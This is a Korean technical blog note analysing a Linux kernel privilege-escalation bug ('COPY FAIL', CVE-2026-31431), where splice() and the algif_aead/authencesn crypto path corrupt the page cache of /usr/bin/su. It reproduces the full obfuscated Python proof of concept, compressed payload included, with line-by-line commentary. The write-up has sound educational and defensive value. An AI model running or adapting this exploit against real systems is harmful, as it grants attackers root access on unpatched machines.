---
title: "COPY FAIL 분석"
category: "Technical Notes"
date: "2026-12-27"
---

# COPY FAIL(CVE-2026-31431)

**COPYFAIL이란?**

Linux 커널의 로컬 권한 상승 취약점이다. 쓰기 권한이 없고 읽기 권한만 있는 파일의 메모리상 내용을 수정한다. 이를 반복하여 root 권한을 얻는다.

**2. 용어 정리**

**(1) 페이지 캐시**

- 디스크 파일의 내용을 커널이 잠시 메모리(RAM)에 보관하는 것이다.
- 이렇게 하면 똑같은 파일 내용이 다시 필요하면 디스크에서 다시 읽지 않고 메모리에 보관되어 있는 내용을 사용할 수 있다.

**(2) splice()함수**

- 파일 데이터를 파이프와 소켓 사이에서 옮길 때 매번 복사하는 대신에 파일의 페이지 캐시를 가리키는 참조 전달하는 함수이다.
- (파이프와 소켓) ==> 파이프와 소켓은 모두 데이터를 주고받는 통로이지만 파이프는 한 프로그램의 데이터를 다른 프로그램이나 처리 단계로 넘기는 통로이다. 소켓은 프로그램이 다른 대상과 데이터를 주고받을 때 사용하는 연결 지점이다.

**(3) algif_aead**

- AEAD는 데이터를 암호화하고 그 데이터가 변조되지 않았는지 확인하는 방식이다.
- algif_aead는 AEAD 요청을 처리하는 커널 구성 요소이다.

**(4) authencesn**

- authencsen : 리눅스 커널의 IPsec의 확장 시퀀스 번호를 포함하여 인증과 암호화 여부를 수행할 수 있도록 해준다.
- IPsec : ip 통신을 암호화하고 중간에 내용이 바뀌었는지 확인하는 보안 기술이다.

**3. 동작 방식**

**1) su 파일을 읽기 전용으로 엶**

**2) AF_ALG 소켓으로 커널의 암호화 기능을 요청**

**3) splice()로 su의 데이터 전달**

- 파일 내용을 복사하는 것이 아닌 su의 페이지 캐시를 가리키는 참조를 전달한다
- 암호화 작업에 전달된 데이터가 메모리상의 su와 연결된다.

**4) 암호화 작업 중 4바이트가 잘못된 곳에 쓰임**

- 취약한 커널에서는 su의 페이지 캐시를 가리키는 부분까지 쓰기가능한 출력 영역에 연결되어있음. 그 결과로 임시로 쓰는 4바이트가 su의 페이지캐시에 들어간다.
- 나중에 암호화인증이 실패해도 이미 발생한 쓰기는 남는다.

**5) 이를 반복한 뒤 su를 실행**

- PoC는 4바이트씩 여러 번 써서 메모리상의 su 동작을 바꾸려고 한다.
- 취약한 환경에서 성공하면 바뀐 코드가 setuid-root 권한으로 실행되어 root 셸로 이어진다.

**4. ROOTCAUSE**

**1) splice()로 파일을 전달하는 부분**

PoC는 읽기 전용으로 연 /usr/bin/su를 splice()로 암호화 기능에 전달한다. 커널은 파일 내용을 전부 복사하지 않고 메모리에 있는 su의 페이지 캐시를 가리키는 참조를 전달할 수 있다. splice()의 자체적인 오류는 아니지만 뒤에 나오는 암호화 코드가 이 참조를 잘못 다루면 실제 파일의 메모리 내용이 영향을 받는조건이 된다.

**2) algif_aead에서 입출력을 구성하는 부분**

암호화 작업에서 입력에는 파일데이터가 들어가고 출력에는 결과가 들어가야한다. 하지만 취약한 커널의 algif_aead는 성능을 위해 입력과 출력을 함께 사용하는 방식을 사용했다. 입력에 있던 인증 태그를 별도로 복사하지 않고 출력 영역 뒤에 참조로 연결했다. 그 결과로 읽기 전용 su의 페이지캐시가 쓰기 가능한 출력 영역에 포함된다.

**3) authencesn에서 임시 데이터를 쓰는 부분**

authencesn은 계산 과정에서 출력 영역을 임시 작업공간으로 사용하여 정상적인 결과 범위를 넘어 4바이트를 사용한다. 그 위치는 안전한 출력 버퍼여야 하지만 2번째 문제 때문에 su의 페이지 캐시를 가리키고 있다. 이 쓰기가 메모리상의 su 내용을 변경한다. 이후 암호화 인증을 실패해도 이미 바뀐 4바이트는 복구되지 않는다.

**5. PoC분석**

~~~python
#!/usr/bin/env python3
~~~

<span style="color: #808080;">- 파일이 직접 실행할 때 python3으로 처리하도록 지정</span>

~~~python
import os as g,zlib,socket as s
~~~

<span style="color: #808080;">- os : 파일과 파이프 처리에 사용</span><br>
<span style="color: #808080;">- socket : 커널 암호화 기능 연결에 사용</span><br>
<span style="color: #808080;">- zlib : 압축된 데이터 해제에 사용</span>

~~~python
def d(x):return bytes.fromhex(x)
~~~

<span style="color: #808080;">- 코드에 16진수 값을 실제 바이트 데이터로 변경</span>

~~~python
def c(f,t,c):
~~~

<span style="color: #808080;">- 대상 파일의 디스크립터, 변경할 위치, 적용할 데이터 조각을 받아 변경 작업을 수행하도록 묶기</span>

~~~python
a=s.socket(38,5,0);a.bind(("aead","authencesn(hmac(sha256),cbc(aes))"));h=279;v=a.setsockopt;v(h,1,d('0800010000000010'+'0'*64));v(h,5,None,4);u,_=a.accept();o=t+4;i=d('00');u.sendmsg([b"A"*4+c],[(h,3,i*4),(h,2,b'\x10'+i*19),(h,4,b'\x08'+i*3),],32768);r,w=g.pipe();n=g.splice;n(f,w,o,offset_src=0);n(r,u.fileno(),o)
~~~

<span style="color: #808080;">- AF_ALG 소켓에서 authencesn을 선택하고 필요한 옵션을 설정</span><br>
<span style="color: #808080;">- splice()로 /usr/bin/su의 파일 페이지를 소켓에 연결</span>

~~~python
try:u.recv(8+t)
~~~

<span style="color: #808080;">- recv() 호출로 커널의 복호화 처리 시작</span><br>
<span style="color: #808080;">- 취약한 커널에서는 이 과정에서 파일의 페이지 캐시에 4바이트 쓰기 발생</span>

~~~python
except:0
~~~

~~~python
f=g.open("/usr/bin/su",0);i=0;e=zlib.decompress(d("78daab77f57163626464800126063b0610af82c101cc7760c0040e0c160c301d209a154d16999e07e5c1680601086578c0f0ff864c7e568f5e5b7e10f75b9675c44c7e56c3ff593611fcacfa499979fac5190c0c0c0032c310d3"))
~~~

<span style="color: #808080;">- /usr/bin/su를 읽기 전용으로 열고 PoC안에 압축해둔 실행 데이터 해제</span>

~~~python
while i<len(e):c(f,i,e[i:i+4]);i+=4
~~~

<span style="color: #808080;">- 4바이트씩 반복</span>

~~~python
g.system("su")
~~~

<span style="color: #808080;">- 결과 확인을 위해 su 실행</span>
